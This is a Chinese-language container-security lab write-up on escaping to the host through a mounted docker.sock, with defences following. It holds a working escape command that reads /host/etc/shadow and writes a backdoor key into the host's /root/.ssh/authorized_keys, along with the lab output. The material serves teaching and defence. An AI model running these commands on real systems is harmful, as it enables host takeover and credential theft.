# 场景 2：挂载宿主 `docker.sock` 逃逸

## 原理说明

`/var/run/docker.sock` 是 Docker daemon 的控制接口（一个 Unix 套接字）。**谁能读写它，谁就等于 root 控制了整台宿主**——因为通过它可以让 daemon 创建任意容器，包括一个把宿主根目录 `/` 挂进去、带 `--privileged` 的容器。

常见的"合理"理由：CI 流水线里要"docker in docker"、监控/管理工具（Portainer、cAdvisor 等）要看容器列表，于是运维顺手 `-v /var/run/docker.sock:/var/run/docker.sock` 把 socket 挂进容器。这个容器哪怕**完全无特权、没有任何 capability**，也已经等价于宿主 root。

关键点：socket 背后的 daemon 以**宿主 root**身份运行，它创建的新容器直接在宿主上落地。容器自身是否特权无关紧要——它只是个"遥控器"。

## 触发命令

```bash
sudo ./run.sh
```

核心等价于：

```bash
# 受害容器：无特权，但挂了 docker.sock（里面需要有 docker 客户端）
docker run --rm -v /var/run/docker.sock:/var/run/docker.sock docker:cli sh -c '
  docker images                           # 已经能指挥宿主 daemon
  # 让宿主 daemon 新建一个挂了宿主 / 的容器，完全控制宿主：
  docker run --rm -v /:/host alpine:latest sh -c "
    cat /host/etc/shadow                  # 读宿主
    echo backdoor > /host/root/.ssh/authorized_keys   # 写宿主（示意）
  "
'
```

> 若容器内没有 docker 客户端，也可以直接用 `curl --unix-socket /var/run/docker.sock` 调 Docker HTTP API 达到同样效果。本 lab 用 `docker:cli` 镜像自带客户端，演示更直观。

## 观察到的逃逸效果

实验机上的真实输出：

```
=== 场景2：容器内挂 docker.sock，借宿主 daemon 逃逸 ===
[容器内] 我是一个无特权容器（没有 --privileged、没加 cap），
[容器内] 但启动时把宿主的 docker.sock 挂了进来。id：uid=0(root) ...
[容器内] 直接和宿主 daemon 对话，列出宿主上的镜像：
docker:cli
alpine:latest
[容器内] 让宿主 daemon 新建一个把宿主 / 挂进来的容器，读写宿主：
    读到宿主标记文件：HOST-SECRET-1798538459-27690
    已向宿主 /root 写入 escape_via_sock.txt
=== 宿主侧验证 ===
[+] 宿主上出现了经由 docker.sock 创建的容器写入的文件： escaped-via-docker-sock-1798538459
```

一个毫无特权的容器，仅凭一个被挂进来的 socket，就读到了宿主 `/root` 下的秘密、并反向往宿主写文件。

## 为什么会这样

- Docker daemon 默认以 **root** 跑，socket 的权限就等于"完整宿主 root"。Docker 官方把挂载 docker.sock 明确列为高危操作。
- 容器的 capability、seccomp、namespace 限制**只约束容器自己的进程**，完全约束不到「让宿主 daemon 代替你去干活」这条路径。
- 这类逃逸不依赖任何内核漏洞或特殊配置，只要 socket 可写即可，因此在真实环境中极为常见且稳定。

## 如何防御

1. **不要把 `docker.sock` 挂进容器**。需要容器构建镜像时，用 **rootless 构建工具**（Kaniko、Buildah、BuildKit rootless）替代。
2. 确需远程管理 Docker 时，走带 **mTLS 的 TCP 端点**并做好授权，而不是裸挂 socket。
3. 用 **socket 代理**（如 `docker-socket-proxy`）只放行只读/白名单 API，禁掉 `container create`、`exec`、`volume` 等危险接口。
4. 考虑 **rootless Docker** 或 **Podman（无守护进程、默认 rootless）**，即便 socket 泄露，拿到的也只是普通用户权限。
5. 在 Kubernetes 中禁止把宿主路径 `/var/run/docker.sock` 作为 `hostPath` 挂载（准入策略拦截）。
6. 运行时监控容器内对 Docker API（尤其 `create`/`start` 带 host 挂载）的调用。

## 清理

```bash
sudo ../../scripts/cleanup.sh
```
